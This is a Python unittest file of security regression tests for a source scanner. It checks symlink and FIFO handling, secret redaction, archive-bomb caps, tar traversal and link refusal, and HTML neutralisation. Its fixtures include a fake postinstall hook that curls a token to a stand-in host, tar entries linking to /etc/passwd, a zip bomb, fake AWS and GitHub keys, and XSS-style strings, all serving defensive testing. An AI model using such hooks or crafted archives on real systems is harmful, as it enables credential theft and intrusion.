"""Security regression tests for scan_source.py."""
from __future__ import annotations

import io
import json
import os
import tarfile
import tempfile
import unittest
import zipfile

from _util import load_script, non_ascii, run_main

ss = load_script("scan_source")
FAKE_AWS = "AKIA" + "ABCDEFGHIJKLMNOP"        # split so this file doesn't trip secret scanners
FAKE_GH = "ghp_" + "a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"


class Symlinks(unittest.TestCase):
    @unittest.skipUnless(hasattr(os, "symlink"), "needs symlinks")
    def test_symlinked_file_outside_tree_is_not_read(self):
        outside = tempfile.mkdtemp()
        secret = os.path.join(outside, "id_rsa")
        with open(secret, "w", encoding="utf-8") as fh:
            fh.write(f'key = "{FAKE_AWS}"\n')
        repo = tempfile.mkdtemp()
        os.symlink(secret, os.path.join(repo, "innocent.js"))
        with open(os.path.join(repo, "index.js"), "w", encoding="utf-8") as fh:
            fh.write("console.log('hi')\n")
        res = ss.scan(repo)
        hits = [f["rule"] for f in res["findings"] if f["file"] == "innocent.js"]
        self.assertEqual(hits, ["file.symlink"], "the link target was read")
        self.assertNotIn(FAKE_AWS, json.dumps(res))


class SpecialFiles(unittest.TestCase):
    @unittest.skipUnless(hasattr(os, "mkfifo"), "needs FIFOs")
    def test_fifo_does_not_hang_the_scan(self):
        repo = tempfile.mkdtemp()
        os.mkfifo(os.path.join(repo, "index.js"))
        with open(os.path.join(repo, "a.js"), "w", encoding="utf-8") as fh:
            fh.write("eval(x)\n")
        res = ss.scan(repo)  # would block forever opening the FIFO
        self.assertTrue(any(f["file"] == "a.js" for f in res["findings"]))


class SecretRedaction(unittest.TestCase):
    def test_secret_values_redacted_in_all_outputs(self):
        repo = tempfile.mkdtemp()
        with open(os.path.join(repo, "a.js"), "w", encoding="utf-8") as fh:
            fh.write(f'const k = "{FAKE_AWS}"; // see ~/.ssh/id_rsa {FAKE_GH}\n')
        with open(os.path.join(repo, "package.json"), "w", encoding="utf-8") as fh:
            json.dump({"name": "x", "scripts": {"postinstall": f"curl -H 'token: {FAKE_GH}' https://e.example"}}, fh)
        out = os.path.join(tempfile.mkdtemp(), "scan.json")
        _, stdout = run_main(ss, [repo, "--out", out])
        md = open(out.replace(".json", ".md")).read()
        for blob in (stdout, open(out).read(), md):
            self.assertNotIn(FAKE_AWS, blob)
            self.assertNotIn(FAKE_GH, blob)
        res = json.load(open(out))
        self.assertTrue(any(f["rule"] == "secret.aws" for f in res["findings"]), "detection must still work")


def _zip(path, files):
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in files:
            z.writestr(name, data)


class ArchiveBombs(unittest.TestCase):
    def setUp(self):
        self.old = (ss.MAX_ARCHIVE_FILES, ss.MAX_ARCHIVE_BYTES)
        ss.MAX_ARCHIVE_FILES, ss.MAX_ARCHIVE_BYTES = 5, 10_000

    def tearDown(self):
        ss.MAX_ARCHIVE_FILES, ss.MAX_ARCHIVE_BYTES = self.old

    def test_zip_file_count_capped(self):
        p = os.path.join(tempfile.mkdtemp(), "many.zip")
        _zip(p, [(f"f{i}.js", "x") for i in range(20)])
        with self.assertRaises(ValueError):
            ss.extract(p)

    def test_zip_total_size_capped(self):
        p = os.path.join(tempfile.mkdtemp(), "bomb.zip")
        _zip(p, [("a.js", "0" * 50_000)])  # compresses to a few hundred bytes
        with self.assertRaises(ValueError):
            ss.extract(p)

    def test_tar_total_size_capped(self):
        p = os.path.join(tempfile.mkdtemp(), "bomb.tgz")
        with tarfile.open(p, "w:gz") as t:
            data = b"0" * 50_000
            ti = tarfile.TarInfo("package/a.js")
            ti.size = len(data)
            t.addfile(ti, io.BytesIO(data))
        with self.assertRaises(ValueError):
            ss.extract(p)

    def test_tar_file_count_capped(self):
        p = os.path.join(tempfile.mkdtemp(), "many.tgz")
        with tarfile.open(p, "w:gz") as t:
            for i in range(20):
                ti = tarfile.TarInfo(f"package/f{i}.js")
                ti.size = 1
                t.addfile(ti, io.BytesIO(b"x"))
        with self.assertRaises(ValueError):
            ss.extract(p)


class TarLinksAndTraversal(unittest.TestCase):
    """The same rules must hold on every Python version (the old <3.12 fallback path is gone)."""

    def test_links_and_traversal_not_extracted(self):
        p = os.path.join(tempfile.mkdtemp(), "evil.tgz")
        with tarfile.open(p, "w:gz") as t:
            for name, kind, target in (("package/link.js", tarfile.SYMTYPE, "/etc/passwd"),
                                       ("package/hard.js", tarfile.LNKTYPE, "/etc/passwd")):
                ti = tarfile.TarInfo(name)
                ti.type, ti.linkname = kind, target
                t.addfile(ti)
            for name in ("../escape.js", "/abs.js", "package/../../escape2.js"):
                ti = tarfile.TarInfo(name)
                ti.size = 1
                t.addfile(ti, io.BytesIO(b"x"))
            ti = tarfile.TarInfo("package/ok.js")
            ti.size = 2
            ti.mode = 0o4755
            t.addfile(ti, io.BytesIO(b"ok"))
        root = ss.extract(p)
        found = []
        for dp, dns, fns in os.walk(root):
            found += [os.path.relpath(os.path.join(dp, f), root) for f in fns]
            for f in fns + dns:
                self.assertFalse(os.path.islink(os.path.join(dp, f)))
        self.assertEqual(found, [os.path.join("package", "ok.js")])
        self.assertFalse(os.stat(os.path.join(root, "package", "ok.js")).st_mode & 0o6000, "setuid bit kept")
        self.assertFalse(os.path.exists(os.path.join(os.path.dirname(root), "escape.js")))


class TerminalOutput(unittest.TestCase):
    def test_stdout_is_ascii(self):
        repo = tempfile.mkdtemp()
        with open(os.path.join(repo, "a.js"), "w", encoding="utf-8") as fh:
            fh.write('eval(x) // \u202e hidden\n')
        _, out = run_main(ss, [repo])
        self.assertEqual(non_ascii(out), [])


class MarkdownOutput(unittest.TestCase):
    def test_file_names_and_snippets_neutralised(self):
        res = {"summary": {"files_scanned": 1, "by_severity": {"high": 1, "medium": 0, "low": 0}, "outbound_hosts": 1},
               "package": {"install_scripts": {}, "lockfiles": ["<img src=x>"], "has_security_md": False, "has_license": False},
               "outbound_hosts": [{"host": "<b>h</b>", "occurrences": 1, "examples": ["<i>f</i>:1"]}],
               "findings": [{"severity": "high", "rule": "r", "file": "<script>a|b", "line": 1,
                             "snippet": "x", "meaning": "<u>m</u>"}]}
        md = ss.to_md(res, "<svg onload=1>")
        for tag in ("<img", "<b>", "<i>", "<script", "<u>", "<svg"):
            self.assertNotIn(tag, md)


if __name__ == "__main__":
    unittest.main()
